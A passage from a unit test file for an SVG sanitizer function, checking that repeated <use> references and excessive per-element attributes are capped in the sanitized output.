    expect(r.svg).toContain('<circle r="2"/>');
  });

  it("bounds `use` amplification", () => {
    const uses = '<use href="#a"/>'.repeat(5000);
    const r = sanitizeSvg(`<svg><defs><g id="a"><rect width="1" height="1"/></g></defs>${uses}</svg>`);
    expect((r.svg.match(/<use /g) ?? []).length).toBeLessThanOrEqual(1024);
  });

  it("limits kept attributes per element", () => {
    const attrs = Array.from({ length: 1000 }, (_, i) => `data-k${i}="v"`).join(" ");
    const r = sanitizeSvg(`<svg><rect ${attrs}/></svg>`);
    expect((r.svg.match(/data-k/g) ?? []).length).toBeLessThanOrEqual(128);
  });
});
